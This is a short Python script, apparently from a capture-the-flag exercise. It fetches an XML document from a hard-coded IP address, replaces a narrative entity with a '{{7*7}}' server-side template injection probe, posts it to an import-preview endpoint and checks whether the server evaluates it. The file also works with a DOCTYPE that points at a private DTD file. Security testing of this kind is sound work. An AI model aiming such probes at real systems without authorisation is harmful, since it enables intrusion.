#!/usr/bin/env python3
"""ALT-012: benign template arithmetic detection in public CTF preview. No secrets."""
import json,time,urllib.error,urllib.request
BASE='http://89.108.127.99:8097'
DOCTYPE=b'<!DOCTYPE m:ClearingEnvelope SYSTEM "file:///app/private/clearing.dtd">'
NARRATIVE=b'<m:Narrative>&footer;</m:Narrative>'
OP=urllib.request.build_opener(urllib.request.ProxyHandler({}))
def request(path,body=None):
    req=urllib.request.Request(BASE+path,data=body,
      method='POST' if body is not None else 'GET',
      headers={'User-Agent':'Meridian-CTF-ALT012/1.0','Accept':'application/json,application/xml',
               **({'Content-Type':'application/xml'} if body is not None else {})})
    try:
        with OP.open(req,timeout=12) as res:return res.status,res.read(50000)
    except urllib.error.HTTPError as ex:return ex.code,ex.read(50000)
def main():
    status,original=request('/api/documents/CLR-2610-071.xml')
    print('ALT012 source GET',status,'bytes',len(original))
    if status!=200 or original.count(NARRATIVE)!=1 or original.count(DOCTYPE)!=1:return
    altered=original.replace(NARRATIVE,b'<m:Narrative>{{7*7}}</m:Narrative>',1)
    time.sleep(2.4)
    code,raw=request('/api/imports/preview',altered)
    try:obj=json.loads(raw)
    except ValueError:obj={}
    if not isinstance(obj,dict):obj={}
    t=obj.get('narrative','')
    if not isinstance(t,str):t=''
    print('ALT012 result',json.dumps({'http':code,'ok':obj.get('ok'),
        'literal_returned':t=='{{7*7}}',
        'rendered_49':t.strip()=='49',
        'narrative_length':len(t),
        'response_json':bool(obj)}))
if __name__=='__main__':main()
